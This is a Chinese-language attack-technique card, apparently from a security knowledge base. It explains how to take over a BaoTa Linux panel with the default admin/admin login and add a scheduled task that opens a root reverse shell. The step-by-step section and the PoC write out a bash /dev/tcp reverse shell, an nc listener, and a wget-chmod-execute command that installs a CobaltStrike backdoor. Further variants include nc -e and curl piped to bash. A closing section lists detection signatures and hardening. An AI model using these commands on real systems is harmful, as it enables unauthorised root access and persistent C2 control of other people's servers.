---
id: web-php-bt-panel-default-credential-scheduled-task-reverse-shell
title: 宝塔面板默认口令 + 计划任务 Shell 脚本：以 root 周期执行 bash /dev/tcp 反弹并下载 C2
type: scenario
domain: web
path: web/php
technique: bt-panel-default-credential-scheduled-task-reverse-shell
aliases:
- 宝塔面板 admin/admin
- 宝塔计划任务反弹 shell
- BT panel cron reverse shell
- 面板任务计划 getshell
- bash /dev/tcp 反弹
tags:
- baota
- bt-panel
- default-password
- scheduled-task
- cron
- reverse-shell
- linux
- rce
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V838
  verified_at: '2026-11-16T01:45:17+08:00'
  notes: 已对照原文（xz.aliyun.com/news/10448）与12张图逐张核对：图11 通过 WebVPN 代理地址 10-30-252-104-8888-p...:8118/login 命中宝塔Linux面板登录页；图12 计划任务表单为『任务类型 Shell脚本、任务名称 shel、执行周期 N分钟 1分钟、脚本内容 bash -i >& /dev/tcp/<IP>/8090 0>&1』，与卡片 PoC 一致；正文 admin/admin 默认口令表格、反弹后 wget CobaltStrike(Cross2) Linux 后门 chmod+x 运行上线均与卡片步骤一致。原文未给面板版本，也未给 C2 上线截图（卡片已注明），confidence medium 合理。dedup 仅自匹配，候选（改 default.db 接管面板、linux cron 反弹等）均 related/new，非同链；dup-scan 无涉及 pair。未设 affected_versions（原文无版本）。未验证点：未复现。卡片未修改。
---

## 一句话结论

宝塔 Linux 面板暴露且仍使用默认/弱口令（如 `admin/admin`）时，登录后在「计划任务」新增一个 Shell 脚本任务，内容为 `bash -i >& /dev/tcp/<IP>/<PORT> 0>&1`，执行周期设为每分钟，面板会以 root 权限周期执行该脚本，从而获得服务器反弹 shell；随后可 `wget` 下载 CobaltStrike 等 Linux 后门并运行上线。

## 原理

- **面板权限即 root**：宝塔面板服务默认以 root 运行，登录面板后拥有的文件管理、计划任务等功能等价于 root 命令执行；弱口令/默认口令直接等于服务器控制权。
- **计划任务是持久化执行通道**：宝塔的「计划任务」底层写入系统 cron（或自身调度器），按设定周期执行 Shell 脚本；任务内容由面板用户控制，因此不需要 Web 漏洞即可执行任意命令。
- **反弹 shell 为什么成立**：Linux `bash` 内建 `/dev/tcp` 伪设备，`bash -i >& /dev/tcp/IP/PORT 0>&1` 把 stdin/stdout/stderr 重定向到攻击端 TCP 连接，交互式 shell 即被送回；cron 以 root 执行任务时反弹回来的就是 root shell。
- **上线 C2**：拿到 shell 后从攻击者 VPS `wget` 下载 Linux beacon/后门，`chmod +x` 后运行，即可进入 C2 管理。
- **前提**：面板可从攻击者位置访问（公网暴露或经 WebVPN/内网代理）；口令为默认/弱口令；面板版本支持 Shell 脚本任务；系统有 bash。

## 触发条件

- 可访问宝塔面板登录页（常见 8888 端口，或经 WebVPN 子域名/加密路径代理到内网 8888）。
- 面板账号使用默认口令（如 `admin/admin`）或可被弱口令爆破。
- 面板计划任务功能可用，系统存在 `bash`。
- 攻击者 VPS 的反弹端口对目标可达。

## 利用步骤

1. 定位面板：内网扫描/WebVPN 代理发现 `http://<host>:8888/login` 或面板指纹（宝塔登录页）。
2. 用默认/弱口令登录（原文为 `admin/admin`）。
3. 进入「计划任务」→ 任务类型选「Shell 脚本」→ 任务名任意（如 `shel`）→ 执行周期选 `N分钟`、填 `1` 分钟。
4. 脚本内容填 `bash -i >& /dev/tcp/<VPS_IP>/<PORT> 0>&1`，点击「添加任务」。
5. 在 VPS 监听端口，等待 cron 触发后获得 root shell。
6. 在 shell 中下载并运行后门：
   `wget http://<VPS_IP>:<PORT>/SHELLCODE && chmod +x SHELLCODE && ./SHELLCODE`
7. 清理计划任务与下载文件（可选），进入 C2 后续操作。

## PoC

```text
# 宝塔面板「计划任务」Shell 脚本内容
bash -i >& /dev/tcp/<VPS_IP>/<PORT> 0>&1
```

```bash
# 攻击端监听
nc -lvnp <PORT>

# 目标 shell 中投放并运行 Linux C2 载荷
wget http://<VPS_IP>:<PORT>/SHELLCODE && chmod +x SHELLCODE && ./SHELLCODE
```

说明：原文以 `admin/admin` 登录面板并通过 1 分钟周期的 Shell 任务反弹成功；未给出面板版本与 C2 上线截图。

## 变体与关联

- [[web-php-bt-panel-default-db-user-table-admin-takeover]]：已有 root/文件权限时离线改 `default.db` 接管面板；本卡是默认口令直接登录后用计划任务执行命令，入口与前提不同。
- [[web-php-bt-panel-phpmyadmin-unauth-direct-login]]：同面板生态的未授权数据库入口，可作为另一条落点。
- 变体（反弹方式）：`nc -e /bin/bash`、`python -c 'import pty...'`、`curl http://vps/x.sh|bash` 等；也可直接在任务里写下载执行命令，不依赖交互 shell。
- 变体（面板）：其他以 root 运行的管理面板（如 aaPanel、1Panel、phpMyAdmin 计划任务/命令功能）同理。
- 边界：面板改过默认口令且强度高、面板仅监听 localhost、启用了面板 SSL/二次验证、cron 被禁用或任务被审计时失败。

## 检测与防御

- **面板加固**：修改默认 `admin` 账号与强随机口令，启用面板 SSL、二次验证、登录 IP 白名单，面板端口不暴露公网；管理面板经 VPN 访问时也要限制普通账号可达。
- **检测**：宝塔计划任务/cron 中出现 `bash -i`、`/dev/tcp/`、`wget http://...` 等特征；短周期（每分钟）新增 Shell 任务；面板登录使用默认账号；目标外连 VPS 端口的异常连接；`bash` 子进程持有网络连接。
- **响应**：删除可疑计划任务与下载文件，重置面板口令，排查 crontab、`/www/server/cron`、`/var/spool/cron` 与面板日志，轮换服务器凭据。
